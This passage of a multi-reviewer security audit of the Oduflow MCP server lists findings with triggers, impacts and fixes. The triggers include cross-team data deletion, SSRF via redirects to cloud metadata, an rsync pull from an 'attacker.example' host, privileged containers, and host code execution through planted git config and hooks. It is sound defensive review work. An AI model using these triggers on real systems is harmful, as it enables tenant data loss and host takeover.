  - `tests/test_overlay_stale_mount.py::TestMountFilestoreClearsStale::test_forced_recovery_ignores_copy_metadata`.
- **Impact:** a bare `pytest` is documented as the local check, but it is red
  on a macOS developer machine; CI (Ubuntu, Python 3.10 only) does not see
  it, and nothing tests the Python 3.12 that the image ships.
- **Fix:** fix the mock; skip or shim the GNU-only script tests on non-Linux;
  make the self-update tests independent of how the venv was created; add
  Python 3.12 to the CI matrix (see INFRA-09).

## MCP server — `src/oduflow/server.py` lines 1–4926 (helpers, environment and Odoo tools)

### SRV-01 · P0 · `create_environment` with a branch named `prod/<name>` deletes a production's kept workspace

- **Addendum (found independently by four reviewers).** Two more ways into
  the same defect:
  1. *A live production can be removed, not only a kept workspace.*
     `delete_environment(env_name="prod/erp")` passes `_reject_prod_env`
     (`server.py:535-537`, a raw prefix test), folds to the production's
     container and workspace, removes the production container and deletes
     `<workspaces>/prod-erp` (filestore, checkout, deploy history), under the
     dev lock key. Over HTTP MCP the middleware
     (`production_access.py:157-159`) rejects an `env_name` argument that
     slugifies to `prod-…`, so this variant is reachable over the stdio/CLI
     transport and through the dashboard route
     `POST /api/environments/prod/erp/delete` (see also WEB-06), not with an
     HTTP dev token. `create_environment(branch="prod/erp")` with `env_name`
     omitted passes the middleware on every transport.
  2. The dashboard create route (`web_ui.py:2515`) calls plain
     `validate_env_name`, not `_validate_dev_env_name` (`web_ui.py:988-995`).

  Other standing states with a workspace but no container: a failed
  `reconfigure_production` swap (PROD-01) and the window at
  `production_ops.py:2603-2612`. Guards to convert to the folded test:
  `env_ops.py:2873`, `:6283`, `:6504`, `:6519`, `server.py:537`,
  `production_ops.py:1259`. Also make `_cleanup_old_environment`,
  `delete_environment` and `adopt_existing_environment` refuse a container
  labelled `oduflow.prod` and a workspace that belongs to a registered or
  tombstoned production.

- **Status:** Verified for the deleted-production trigger. The two timing
  windows (during `create_production`, during a production container
  recreate) and the REST dashboard create path were not traced.
- **Where:** `src/oduflow/production_access.py:157-160` (the middleware
  inspects only the argument named `env_name`); `src/oduflow/server.py:1220`,
  `:1230` (`resolved_env_name = validate_env_name(env_name or branch)`);
  `src/oduflow/docker_ops/env_ops.py:2870-2877` (raw
  `env_name.startswith("prod-")` test); `:2960` → `:1926-1968`
  (`_cleanup_old_environment`); `src/oduflow/naming.py:302`, `:370-371`
  (`/` is folded to `-`); `docker_ops/production_ops.py:379-380`, `:388`.
- **Trigger:** with an ordinary team dev credential, call
  `create_environment(branch="prod/erp", repo_url=..., odoo_image=...)` with
  `env_name` omitted, while production `erp` of the same team has no Odoo
  container. That is the default state after `delete_production("erp")`
  (`drop_database=False` keeps the database and the workspace). No malice is
  needed, only a branch named `prod/<production name>`; the branch does not
  even have to exist, because the cleanup runs before the clone.
- **Impact:** `"prod/erp"` passes every namespace check (none of them
  slugifies), yet `get_workspace_path("prod/erp")` and the production's
  `_workspace()` are the same directory, `<workspaces_dir>/prod-erp`.
  `_cleanup_old_environment` runs `shutil.rmtree` on it: the production
  filestore, repository, `odoo.conf`, deploy history, `env_credentials.json`
  and the `deleted.json` tombstone are gone. The kept database in the
  production cluster loses its tombstone and credentials, so the purge sweep
  never finds it. Afterwards a dev environment owns the container name
  `<prefix><team>-prod-erp-odoo`, so `create_production("erp")` fails. The
  locks do not help: the dev call locks key `prod-erp`, production operations
  lock `prod:<team>:erp`.
- **Evidence:**
  ```python
  # production_access.py:157-160
  if (
      slugify_branch(str(args.get("env_name", ""))).startswith("prod-")
      or args.get("cluster") == "prod"
  ):
  # env_ops.py:2870, 2873
  env_name = env_name or branch
  if env_name.startswith(PROD_ENV_PREFIX):
  # naming.py:371
  return os.path.join(workspaces_dir, env_name.replace("/", "-"))
  # env_ops.py:1965-1968
  workspace_path = get_workspace_path(env_name, team.workspaces_dir)
  if os.path.exists(workspace_path):
      _unmount_filestore(env_name, team)
      shutil.rmtree(workspace_path)
  ```
- **Fix:** use one helper, `slugify_branch(name).startswith("prod-")`,
  everywhere the production namespace is tested (`_reject_prod_env`,
  `_create_environment_impl`, the rename and switch checks at
  `env_ops.py:6283`, `:6504`, `:6519`), and call it in
  `server.create_environment` on the resolved name before the lock and before
  `adopt_existing_environment`. Independently, make
  `_cleanup_old_environment` refuse a workspace that carries production
  markers (tombstone, registry record) instead of trusting the name. Check the
  dashboard create path for the same gap. `odoo_ops.py:701`, `:781`, `:980`
  already use the slugified test.

### SRV-02 · P1 · Lock keys are forgeable and not team-scoped: one team can block another team's operations

- **Addendum (three reviewers).** The dashboard has the same raw acquire:
  `web_ui.py:4880`, `:4920` (attachment upload and delete), `:5877`, `:5936`
  (connect), `:1889-2321`. `{branch}` is used as a lock key with no
  validation. Fixed keys need no knowledge of another team:
  `prod:__cluster__` (blocks scheduled base backups,
  `backup_scheduler.py:278-281`, which return silently on `BusyError`),
  `prod-backups:<team>`, `images:cleanup`. Any `prod:` key also joins
  `_active_prod_keys`, so cluster PITR (`acquire_system`) is refused.
  `create_environment(env_name="prod:__cluster__", ...)` holds the key through
  the clone, the template copy and the image pull (minutes). Each distinct
  name leaves a lock file and an `_env_locks` entry that are never removed.
  Fix addition: reject `:` in `validate_env_name`, and run that validation in
  `with_env_lock` and in every `{branch}` handler before acquiring.
- **Note on intent.** The docstring of `_canonical_env_key`
  (`locking.py:43-45`) says plain keys are deliberately not team-scoped
  ("a brief false BusyError, never corruption"), and one reviewer rejected
  the cross-team contention for that reason. The entry stands because the
  docstring's two assumptions do not hold: the hold is not brief (trigger 2,
  up to 60 minutes, at the caller's choice), and the claim that structured
  keys cannot be produced from a name is false (`validate_env_name` accepts
  `:`, trigger 1). Trigger 1 is a defect under any reading; trigger 2 needs
  the keys to become team-scoped.

- **Status:** Verified (key construction). How long variant (1) holds the lock
  depends on how Docker answers a lookup of an invalid container name; not
  observed.
- **Where:** `src/oduflow/locking.py:31-49` (`_canonical_env_key` returns any
  key containing `:` unchanged, and plain keys are slugified but not
  team-scoped); `src/oduflow/naming.py:46-89` (`validate_env_name` accepts
  `:`); `src/oduflow/server.py:1220-1230`, `:2524-2528`, `:2880-2884`;
  `src/oduflow/backup_scheduler.py:188-197`, `:279-281`.
- **Trigger:**
  1. Any team token calls `create_environment(env_name="prod:2:erp", ...)`
     (or `prod:__cluster__`, `prod-backups:2`, `tpl:2:<template>`,
     `svc:2:<service>`), or passes such a value as `new_name` to
     `update_environment` / `switch_branch`.
  2. With no special characters at all: team A runs
     `run_odoo_command(env_name="main", command="sleep 3500")` and holds the
     key `main` for up to 60 minutes.
- **Impact:** for (1), team 2's production tools and deploys get `BusyError`,
  scheduled snapshots and base backups are skipped on every contended tick,
  and cluster PITR is refused while a `prod:` key is held. For (2), every
  env-locked tool of every other team on its own environment `main` fails,
  and the reaper skips it. The `BusyError` text also names the holder's
  operation and progress.
- **Fix:** reject `:` in `validate_env_name` (better: an explicit allowed
  character set) and validate `new_name` before acquiring. Build dev
  environment keys in one helper as `env:{team_id}:{slug}` so a plain name can
  never alias a structured key or another team's environment.

### SRV-03 · P1 · `http_request_to_odoo` follows redirects: SSRF from the server process, available to scoped tokens

- **Status:** Verified.
- **Where:** `src/oduflow/docker_ops/odoo_ops.py:1598-1637` (tool at
  `server.py:3961`).
- **Trigger:** a team token or a scoped per-environment token makes its own
  Odoo answer some path with `302 Location: http://169.254.169.254/...`,
  `http://127.0.0.1:<port>/...` or another team's container address, then
  calls `http_request_to_odoo(path="/that/path", headers={...})`.
- **Impact:** `urllib.request.urlopen` uses the default opener, which follows
  redirects to any URL and forwards the caller-supplied headers. Status,
  headers and the first 100,000 characters of the body are returned. The
  request originates in the Oduflow server's network namespace, which reaches
  host loopback services and every team's Docker network. The code comment at
  `:1598-1602` shows the no-pivot invariant is intended; the leading-slash
  guard covers only the first URL. Also `resp.read()` is unbounded and the
  timeout is per socket operation.
- **Fix:** use an opener whose redirect handler refuses redirects (return the
  3xx to the caller) or re-validates every hop against the environment's base
  URL; cap the body read and enforce a total deadline.

### SRV-04 · P1 · `read_output` does not check team or environment for development outputs; ids are 32-bit

- **Addendum (three reviewers).** Two more defects of the same global cache:
  (a) eviction is global oldest-first over 50 entries
  (`output_cache.py:119-127`), so one caller's 50 outputs evict every other
  team's and every production's cached outputs; (b) entries are stored as
  `output.splitlines()` (`:82`), so 10 MB of very short lines costs roughly
  200 MB, and 50 such entries roughly 10 GB, inside the server process (an
  estimate from object sizes, not measured). `artifact_tokens.py:37`,
  `:75-77` has the same cross-team eviction for one-time download links
  (cap 20). Fix addition: per-team budgets for entries and bytes; keep the
  text as one string with a line-offset index.

- **Status:** Verified.
- **Where:** `src/oduflow/server.py:337-352` (`team_id` is stored only for
  production outputs), `:2990-2996`; `src/oduflow/output_cache.py:91`
  (`secrets.token_hex(4)`); `src/oduflow/production_access.py:166-176`;
  `src/oduflow/scoped_access.py:63` (`read_output` is on the scoped
  allowlist).
- **Trigger:** any authenticated caller, including a scoped per-environment
  token, calls `read_output(output_id=...)` with an id it learned or guessed.
  The cache is one process-wide store of up to 50 live entries; with 32-bit
  ids a blind guess needs about 86 million calls on average, and no rate
  limit was found.
- **Impact:** a hit returns another team's or another environment's cached
  tool output (`run_db_query` results, shell output, install logs), and
  `mode="info"` reveals the source tool and its arguments. Because the 50
  entries are shared, one team's burst of large outputs evicts every other
  team's entries.
- **Fix:** always store the team id, and the environment name for environment
  tools; in `read_output` require the caller's team to match and, for a scoped
  token, the environment to match. Use ids of at least 128 bits and make the
  entry cap per team.

### SRV-05 · P1 · Tenant-controlled container output is read into server memory without a bound

- **Status:** Verified (the read sites); the out-of-memory outcome follows
  from them and was not reproduced.
- **Where:** `src/oduflow/server.py:4369-4379` (`run_db_query`), `:4113`
  (`run_odoo_command`), `:4020` (`search_in_odoo`), `:2417`
  (`get_environment_logs`), `:3831` (`read_file_in_odoo`);
  `src/oduflow/docker_ops/odoo_ops.py:615-618`, `:951-953`, `:964-967`,
  `:1569-1575`, `:248`.
- **Trigger:** one call from any team or scoped token, also by accident:
  `run_db_query(query="SELECT repeat('x', 1000000000)")`, a `SELECT *` over a
  table with large columns, `run_odoo_command(command="yes")`,
  `get_environment_logs(n_lines=10**9)`.
- **Impact:** `exec_run` and `container.logs` return the complete output as
  one `bytes` object, which is then decoded and split. The single shared
  Oduflow process (all teams, the backup scheduler, in-flight production
  deploys) is driven out of memory. The `max_rows` truncation and the 10 MB
  cache cap apply only after everything has been read.
- **Fix:** read exec and log output as a stream with a byte cap (keep head
  and tail) and stop once the cap is hit; clamp `n_lines`; cap `read_range`
  output like the whole-file read.
- **Addendum (second reviewer).** More sites of the same pattern:
  `docker_ops/odoo_ops.py:533-555` (`read_range` bypasses the file size
  limit that the whole-file read enforces), `:1569-1578`, `:248-266`,
  `:1632`; `docker_ops/volume_file_ops.py:91-92`, `:301-327`. The service
  and volume tools are listed in SRV-16, the dashboard log endpoints in
  WEB-09, the template restore client in SYS-16. One bounded-read helper
  should serve all of them.

### SRV-06 · P1 · `attach_filestore` over HTTP runs `rsync -a` from a caller-chosen remote as root, with no timeout

- **Addendum (second reviewer).** `rsync -a` implies `--devices --specials`.
  When Oduflow runs as root, a hostile sender's device node is created in the
  staging directory, and `_copy_normalized_filestore_tree`
  (`system_ops.py:257-270`) skips only symbolic links before `shutil.copy2`.
  A block-device node therefore copies raw host disk content into the
  template filestore, which the tenant reads through an environment; a
  `/dev/zero`-style node writes until the disk is full. The host part of the
  source is not passed through `url_safety`. Fix addition:
  `-rt --no-devices --no-specials --no-links`, `--timeout`, `--max-size`;
  accept only regular files (`fsutil.copy_tenant_tree` already does);
  `assert_allowed_host`.

- **Status:** Verified (the command line and the missing timeout). The
  device-node outcome relies on rsync and `shutil` semantics and was not
  executed: **needs confirmation**.
- **Where:** `src/oduflow/docker_ops/system_ops.py:375-383`
  (`_run_rsync_source`), `:392-404`, `:246-270`
  (`_copy_normalized_filestore_tree`); tool at `server.py:1847`.
- **Trigger:** a team token calls
  `attach_filestore(source="rsync://attacker.example/mod/")`. The remote
  serves a character device node under a filestore-shaped path, or never
  finishes the transfer.
- **Impact:** `-a` includes `--devices --specials`, and a root receiver
  creates the nodes. The copy loop skips only symlinks, so it would open the
  device and copy until the disk that holds every team's data is full.
  Independently, `subprocess.run` has no timeout, so a stalled remote pins a
  worker thread and the template lock indefinitely.
- **Fix:** call rsync with `--no-devices --no-specials --no-owner --no-group
  --no-links` (or `-rt` instead of `-a`), plus `--timeout`, a `subprocess`
  timeout and a size cap; in the copy loop accept only regular files.

### SRV-07 · P2 · `_resolve_team` falls back to the Host header when a verified token maps to no team

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/server.py:237-253`;
  `src/oduflow/oauth_provider.py:691-698`.
- **Trigger:** the operator removes or renames a `[team.X]` section and
  restarts; a member still holds an OAuth access token minted less than an
  hour earlier and sends a request with `Host: <another team's hostname>`.
- **Impact:** the request is resolved to the team named by the Host header,
  with that team's full dev tool surface, for the token's remaining lifetime.
- **Fix:** if an access token is present and does not map to a configured
  team, raise instead of falling through; reject stored tokens whose team no
  longer exists.

### SRV-08 · P1 · Team ids are unvalidated, so resource names are ambiguous across teams; one team can destroy or read another team's data

- **Addendum (six reviewers reported this root cause).** More sinks, numbered
  after the three below:
  4. **Container names.** Teams `acme` and `acme-dev`: `acme` addressing
     environment `dev-main` resolves to the `main` container of `acme-dev`.
     Lookups with no `_assert_team_owns` label check: `web_ui.py:2288-2308`
     (`api_env_vars` returns the other team's `oduflow.env_vars` label),
     `:6198-6252` (`ws_terminal` starts an exec in the other container),
     `env_ops.py:4296-4303` (`require_environment`, so share links can be
     minted), `:5100-5112` (`get_environment_info`), `:6770-6797`, `:6943`
     (`update_environment` stops the other team's container). One reviewer's
     AST scan counted 18 functions in `env_ops.py` and 9 in `odoo_ops.py`
     that fetch a container by name without a label check.
  5. **Template databases** `oduflow_template_{team}_{name}`
     (`naming.py:482-487`) collide the same way.
  6. **Quota and placement.** `get_team_db_usage_bytes`
     (`system_ops.py:1219-1233`) charges the other team's databases to this
     team; migration 0002 (`migrations.py:182-184`) can leave them in the
     wrong tablespace.
  7. **Reserved words.** Team ids `template` and `service` produce prefixes
     (`oduflow_template_`, `oduflow_service_`) that match every team's
     template or service databases.
  8. **OAuth.** With teams `x` and `team_x`, a minted token of team `x`
     resolves to team `team_x` (AUTH-01).

  The Server settings console accepts `_` and `-` in ids
  (`config_schema.py:71`, `COLLECTION_KEY_RE`).

- **Status:** Verified (the name renderings, the unvalidated ids, the
  team-limited guards). Found independently by four reviewers. Needs a
  configuration where one team id is a separator-prefix of another; it cannot
  happen with purely numeric ids. `docs/security.md:58` uses
  `[team.acme-dev]` as its example id.
- **Root cause:** `src/oduflow/settings.py:1124-1125` takes team ids verbatim
  from TOML keys, and names are built by plain concatenation:
  - databases `oduflow_{team_id}_{slug}` (`src/oduflow/naming.py:288-289`)
    and roles `u_{team}_{slug}` (`src/oduflow/env_credentials.py:15-18`);
  - volumes `oduflow-vol-{team_id}-{name}`
    (`docker_ops/volume_ops.py:33-35`);
  - containers `{prefix}{team_id}-{env}-odoo` (`naming.py:302`).
  `naming.py:161-171` documents the ambiguity but applies a digest only to
  service-database identifiers.
- **Sinks:**
  1. **Create drops another team's database.** Teams `acme` and `acme_dev`;
     `acme_dev` has environment `main` (database `oduflow_acme_dev_main`). A
     member of `acme` creates environment `dev_main`. The collision guard
     lists only the caller's team (`docker_ops/env_ops.py:2917-2933`), so
     `_cleanup_old_environment` (`:1948-1961`) drops the other team's live
     database with `WITH (FORCE)`, and the shared role's password is reset.
  2. **`cleanup_orphans` claims another team's databases and roles by
     prefix.** `docker_ops/system_ops.py:7046-7069`, `:7104-7126`, removal at
     `:7184-7193`, `:7221-7228`. Cleanup for `acme` (CLI
     `oduflow cleanup --force`, or the dashboard confirm) drops every
     `oduflow_acme_dev_*` database and `u_acme_dev_*` role while that team's
     environments are running.
  3. **Volume tools address another team's volume.** Teams `acme` and
     `acme-dev`: `(acme, "dev-data")` and `(acme-dev, "data")` render to the
     same Docker volume, and no lookup checks the volume's team label
     (`docker_ops/volume_file_ops.py:31-39`, `volume_ops.py:121-128`,
     `:149-172`, `:276-281`; tools at `server.py:5694-5859`,
     `create_service`/`update_service` `volumes=`). Team `acme` reads,
     overwrites, deletes or mounts the other team's volume.
- **Fix:** validate team ids at load time (lowercase alphanumerics, no `_` or
  `-`, or refuse ids that are separator-prefixes of one another); resolve
  volumes through a helper that also requires the team label (the volume
  counterpart of `env_ops._assert_team_owns`); before any drop, verify the
  database or role belongs to the calling team; in `cleanup_orphans`, skip
  anything another configured team's naming function can produce.

### SRV-09 · P1 · All tools share AnyIO's default 40-thread limiter; lock-free calls with no overall timeout can stall the whole server

- **Addendum (raised from P2; second reviewer).** A concrete trigger exists
  for a scoped token. docker-py waits for exec output with no deadline and
  `container.wait()` passes `timeout=None` (`docker_ops/odoo_ops.py:213`,
  `:331`, `:913`, `:950`, `:1186`, `:1569`; `docker_ops/client.py:109`).
  `search_in_odoo` takes no lock. A scoped-token holder creates a FIFO
  (`run_odoo_command(env, "mkfifo /tmp/f.py")`) and sends 40 concurrent
  `search_in_odoo(env, pattern="x", path="/tmp/f.py")` calls; each blocks one
  thread of the shared limiter, and every MCP tool and every `_offload`
  dashboard handler stops for all teams. That grep blocks on a FIFO operand
  was not executed (**Needs confirmation**). `/healthz` exhausts the same
  pool (STK-04). Fix addition: a server-side deadline on every exec and every
  helper `wait`, and a bounded limiter per team or token.

- **Status:** Reported, medium confidence.
- **Where:** `src/oduflow/server.py:490`
  (`anyio.to_thread.run_sync(_run)`);
  `docker_ops/odoo_ops.py:1569` (the `grep` exec has no timeout),
  `:1628-1632`.
- **Trigger:** one team or scoped token issues 40 concurrent lock-free calls
  that do not return (`search_in_odoo` over a huge tree, or
  `http_request_to_odoo` against an endpoint that drips bytes).
- **Impact:** every other MCP call of every team queues, as do Starlette
  thread-pool users and scoped-token authentication.
- **Fix:** give tool execution its own limiter with a per-team or per-token
  concurrency cap; put a wall-clock bound on every lock-free exec and HTTP
  call.

### SRV-10 · P2 · The reaper acts on a stale snapshot and can delete an environment that was just started

- **Addendum (second reviewer).** `reaper.py:128`, `:137-142`, `:160-172`,
  `:73-81`. The lock-free wake used by `odoo_*` and `http_request_to_odoo`
  never holds the environment lock, so `_auto_delete` can acquire it while
  the environment is in use. Fix addition: after acquiring the lock, re-read
  the container status and the activity record and re-evaluate the
  threshold; for delete also take the `env_wake_key` mutex.

- **Status:** Reported, medium confidence (`delete_environment` was read only
  at its head).
- **Where:** `src/oduflow/reaper.py:73-92`, `:124-172`;
  `docker_ops/env_ops.py:4385-4388`, `:4785-4810`; the lock-free wake path at
  `server.py:544-557` widens the window.
- **Trigger:** an environment has been stopped longer than
  `auto_delete_hours`. A sweep lists environments and activity records once,
  then spends time on earlier entries; meanwhile a user starts that
  environment and the call finishes.
- **Impact:** the sweep reaches the entry with the old `status` and
  `stopped_at`, takes the free lock and deletes the running environment, its
  database and workspace.
- **Fix:** inside `_auto_delete` and `_auto_stop`, after acquiring the lock,
  re-read the container status and the activity record and re-evaluate the
  deadline.

### SRV-11 · P2 · Strict UTF-8 decoding turns a completed command into "invalid input" and skips the post-install restart

- **Addendum (raised from P3; second reviewer).** The strict decode is at
  `docker_ops/odoo_ops.py:218`, `:266`, `:332`, `:509`, `:516`, `:526`,
  `:548`, `:569`, `:618`, `:914`, `:967`, `:1191`, `:1356`, `:1570`;
  `docker_ops/service_ops.py:1635`, `:1664`;
  `docker_ops/volume_file_ops.py:141`, `:315`, `:379`. A multi-byte character
  cut by Docker's 16 KB log-line split is enough. A module install, upgrade
  or test run that took minutes and succeeded is reported as an opaque
  failure, and the caller may repeat a command that is not idempotent. Fix:
  one shared helper that decodes with `errors="replace"`
  (`odoo_ops.py:955`, `:1632` already do).

- **Status:** Reported, high confidence.
- **Where:** `docker_ops/odoo_ops.py:266`, `:332`, `:509-569`, `:618`, `:967`,
  `:1570`; `src/oduflow/server.py:477-488`, `:3473-3478`.
- **Trigger:** container output contains one byte that is not valid UTF-8.
- **Impact:** `bytes.decode("utf-8")` raises `UnicodeDecodeError`, a
  `ValueError`, which `handle_errors` reports as input validation. The command
  has already run and its output and exit code are lost. In
  `install_odoo_modules` / `upgrade_odoo_modules` the restart that follows a
  zero exit code never runs.
- **Fix:** decode container output with `errors="replace"` everywhere.

## MCP server — `src/oduflow/server.py` lines 4927–end (services, volumes, productions, CLI)

Unless an item says otherwise, status is **Reported** (one reviewer read the
full path).

### SRV-13 · P1 · `privileged`, `host_mode` and raw external volumes are available to every team credential with no operator gate

- **Addendum (second reviewer).** That reviewer rates this P0 by outcome
  under the multi-tenant threat model; it is listed as P1 here only because
  spec 0007 records the options as deliberate. `net_admin` / `cap_add`
  (`service_ops.py:604-607`) and the REST equivalents
  (`web_ui.py:4208-4224`, `:4311-4323`) belong to the same gate.

- **Status:** Verified (the options are passed straight through and no setting
  gates them). **Needs an owner decision:** spec 0007 lists these as service
  options and `docs/services.md:180` documents "full host access", but spec
  0027 targets mutually-untrusting teams and does not list team credentials as
  host-equivalent.
- **Where:** `src/oduflow/server.py:5093-5096`, `:5135-5138`
  (`create_service`), `:5180-5183`, `:5238-5241` (`update_service`),
  `:5510-5513` (`restore_service`), `:5604-5638` (`run_service_command`);
  `docker_ops/service_ops.py:494-496`, `:604-607`;
  `docker_ops/volume_ops.py:283-299`.
- **Trigger:** a team token calls
  `create_service(name="x", image="alpine", privileged=True, command="sleep infinity")`
  then `run_service_command("x", ...)`; or `host_mode=True`; or
  `volumes="<any host Docker volume not starting with oduflow->:/x"`.
- **Impact:** a privileged container is root on the host (disks, Docker
  socket, every team's data). `host_mode` reaches loopback-bound backends.
  The raw-name fallback mounts volumes of unrelated workloads.
- **Fix:** operator-owned gates (`allow_privileged_services`,
  `allow_host_mode`, `allow_external_volumes` per team, default off),
  enforced inside `service_ops.create_service` so MCP, REST, stack apply and
  preset restore are all covered.

### SRV-14 · P2 · Concurrent service operations of one team lose each other's presets

- **Where:** `docker_ops/service_presets.py:98-100`, `:126-130`
  (load–modify–save of the per-team `service_presets.json` with no common
  lock); `docker_ops/service_ops.py:614-621`, `:646`, `:920`; per-service
  locks at `server.py:5086`, `:5173`, `:5273`, `:5486`.
- **Impact:** two parallel `create_service` calls for different services drop
  one preset, or a deleted preset comes back; a later `restore_service` fails.
- **Fix:** serialize inside `save_preset` / `delete_preset` with a team-scoped
  mutex plus a file lock (as `production_registry._registry_lock` does).

### SRV-15 · P2 · `run_service_command` has no execution bound

- **Where:** `src/oduflow/server.py:5604-5638`;
  `docker_ops/service_ops.py:1661-1663` (compare the `timeout 60m` wrapper at
  `docker_ops/odoo_ops.py:613-617`).
- **Impact:** `redis-cli monitor`, `tail -f` or `sleep infinity` never
  returns; the worker thread stays occupied and the per-service lock stays
  held, so update, restart, delete and restore of that service return busy and
  no MCP tool can release it.
- **Fix:** run through the low-level exec API with a server-side deadline,
  kill the exec's process when it passes, release the lock.

### SRV-16 · P2 · Service and volume tool output is read whole and decoded strictly

- **Where:** `server.py:5588-5601` (`get_service_logs`), `:5626-5638`,
  `:5740-5768`, `:5798-5832`; `docker_ops/service_ops.py:1634-1635`, `:1664`;
  `docker_ops/volume_file_ops.py:109`, `:141`, `:315`, `:320-321`;
  `docker_ops/client.py:109-117`.
- **Impact:** same two defects as SRV-05 and SRV-11 on the service side.
  `get_service_logs(n_lines=-1)` returns the whole unrotated log (docker-py
  turns a negative `tail` into `all`; service containers have no
  `log_config`) as one uncached response; `read_range` switches off the
  100 KB cap. One non-UTF-8 byte makes logs unreadable and reports a command
  that already ran as failed.
- **Fix:** clamp `n_lines`, decode with `errors="replace"`, route
  `get_service_logs` through `_maybe_cache`, cap bytes when collecting output.

### SRV-17 · P2 · `create_production` and `reconfigure_production` run any image already present in the shared Docker daemon

- **Status:** Reported, medium confidence.
- **Where:** `docker_ops/production_ops.py:1802-1808`, `:2521-2528`,
  `:1580-1581` (a failed pull is downgraded to a warning and the local copy is
  used); `docker_ops/env_ops.py:3261-3263` has the same fallback. The service
  path refuses this (`service_ops.py:121-138`).
- **Impact:** a team that knows another team's staging tag
  (`oduflow-build/team-<id>:bld-<12 hex>`) or a private image present locally
  runs its own code inside that image and reads what is baked into it.
- **Fix:** one image-resolution helper for services, productions and
  environments that rejects a staging repository that is not the caller's.

### SRV-18 · P2 · `--log-level warning|error` starves the startup watchdog, which then kills a slow but healthy start

- **Status:** Reported, medium confidence (derived from reading, not a run).
- **Where:** `src/oduflow/server.py:8998-9001`, `:9044-9072`;
  `src/oduflow/startup_watchdog.py:42`, `:56-65`, `:120-121`, `:139-153`.
- **Impact:** the watchdog treats log records reaching a handler on the
  `oduflow` logger as heartbeats. With the root level at WARNING every INFO
  progress record is dropped first, so after 900 s the watchdog calls
  `os._exit(1)` in the middle of a PostgreSQL major-version migration or a
  stack apply, and systemd restarts into the same situation.
- **Fix:** keep the `oduflow` logger at INFO and apply `--log-level` on the
  output handler, or have long startup steps call `watchdog.beat()`.
- **Addendum (found independently by a second reviewer).** The shipped
  systemd unit has `Restart=always` and `StartLimitIntervalSec=0`, so the
  kill repeats without end. A kill that lands between the removal of an
  environment container and its recreation produces the state that STK-01
  then destroys.

### SRV-19 · P2 · `oduflow cleanup --dry-run --force` deletes

- **Status:** Verified.
- **Where:** `src/oduflow/server.py:8835-8846` (flags), `:9199-9206`
  (`dry_run=not args.force`; `args.dry_run` is never read).
- **Impact:** an operator who adds `--dry-run` to a command line that already
  carries `--force` gets a real run; with `--purge-deleted-productions` the
  kept production databases and workspaces are dropped permanently.
- **Fix:** a mutually exclusive argparse group, or
  `dry_run = args.dry_run or not args.force`.

### SRV-20 · P3 · `list_productions` returns the raw output tail of each production's last failed deploy

- **Where:** `src/oduflow/server.py:6182-6194`;
  `docker_ops/production_ops.py:3812`, `:790-793`.
- **Impact:** up to 16 KB of log text per production in the discovery call an
  agent makes first; `production_deploys` strips it unless asked.
- **Fix:** apply `production_ops.strip_deploy_output` to `last_deploy`.

## Environments — `src/oduflow/docker_ops/env_ops.py` lines 1–3520 (create path)

Unless an item says otherwise, status is **Reported**.

### ENV-01 · P0 · The tenant-writable `.git` of the managed clone gives host code execution through host-side git

- **Addendum (found independently by four reviewers).** More host git calls
  in the same clone: `git_ops.py:768-807` (`fetch_branch`), `:810-849`
  (`checkout_branch`, which runs a planted `post-checkout` hook),
  `env_ops.py:5845`, `:5872`, `:6377`, `:6418`; and
  `docker_ops/build_ops.py:180-186`, `:208-212` (`git rev-parse` and
  `git archive`). For the last one, a `[filter "x"] smudge = <cmd>` entry in
  `.git/config` plus `* filter=x` in `.git/info/attributes` runs on the host
  when `start_image_build(env)` is called; that tool is on the scoped
  allowlist (`scoped_access.py:95`). That `git archive` applies smudge
  filters was not executed. A share-link holder reaches all of this without a
  team credential: `GET /api/environments/<env>/mcp-access` (scoped
  allowlist) returns the scoped MCP URL and token, and
  `POST /api/environments/<env>/sync` triggers the pull. `_GIT_BASE_ENV`
  copies `os.environ`, so the command also inherits the server's environment.
  Production mounts its main repository read-write too
  (`production_ops.py:1512`); no root exec path into a production container
  was traced. Not checked: rootless Docker or user-namespace remapping, which
  would stop container root from writing the bind mount.

- **Status:** Verified by reading the full path (rw mount, root exec in the
  container, unhardened host git). The exploit itself was not run.
- **Where:** `docker_ops/env_ops.py:3164` (the clone, `.git` included, is
  bind-mounted read-write at `/mnt/extra-addons`); host git runs in that
  clone at `src/oduflow/git_ops.py:700-733` (`pull_repo`: `rev-parse`,
  `fetch`, `reset --hard`) and `env_ops.py:2408-2415`
  (`_delete_branch_on_origin`); git environment at `git_ops.py:17-47`;
  `docker_ops/odoo_ops.py:612-617` (`exec_run(..., user=user)`).
- **Trigger:** a team user, or the holder of a scoped `/mcp/<env>` token
  (both tools are on the scoped allowlist, `scoped_access.py:58`, `:73`),
  calls `run_odoo_command(env, "...", user="root")` and writes
  `/mnt/extra-addons/.git/config` (for example `core.fsmonitor`,
  `credential.helper = !cmd`, or `remote.origin.url = ext::...` with
  `protocol.ext.allow = always`) or a script in `.git/hooks/` (for example
  `reference-transaction`). They then call `pull_and_apply`, or
  `delete_environment(delete_branch=True)`.
- **Impact:** the Oduflow process (root by default,
  `docs/installation.md:34`) runs `git -C <workspace>/repo ...`, which
  honours that repository's config and hooks. The tenant's command runs on
  the host as Oduflow: every team's data, the Docker socket, `oduflow.toml`.
- **Evidence:**
  ```python
  # env_ops.py:3164
  odoo_volumes = {repo_path: {"bind": "/mnt/extra-addons", "mode": "rw"}}
  # git_ops.py:17-21 — no config hardening
  _GIT_BASE_ENV = {**os.environ, "GIT_TERMINAL_PROMPT": "0", "HOME": ...}
  # git_ops.py:731
  ["git", "-C", repo_path, "reset", "--hard", f"origin/{branch}"],
  ```
  `grep` finds no `safe.directory`, `core.hooksPath`, `GIT_CONFIG_NOSYSTEM`
  or fsmonitor override anywhere in `src/`.
- **Fix:** take git metadata out of the tenant-writable mount: clone with
  `--separate-git-dir` into an unmounted workspace path, or bind `repo/.git`
  read-only over the rw mount. A config deny-list on the host git calls is not
  enough on its own (local config has many exec gadgets), but add
  `-c core.hooksPath=/dev/null -c core.fsmonitor=false` as defence in depth.
  Extra-addons checkouts are mounted read-only and are not affected.

### ENV-02 · P0 · The host reads tenant repository files through symlinks and hands the contents to the tenant

- **Addendum (three reviewers).** A third sink, the strongest one, is the
  sanitizer: `src/oduflow/sanitizer.py:53-64` (the glob deliberately keeps
  symlinks), `:96-119` (`.sql`), `:141-153` (`.py`), `:424`; call site
  `env_ops.py:1900-1904`. A repository ships
  `.oduflow/odoo_sanitize/01_leak.py` as a symlink to a host file. The host
  opens it and passes the **whole file** as the argument of `python3 -c`
  inside the tenant's container
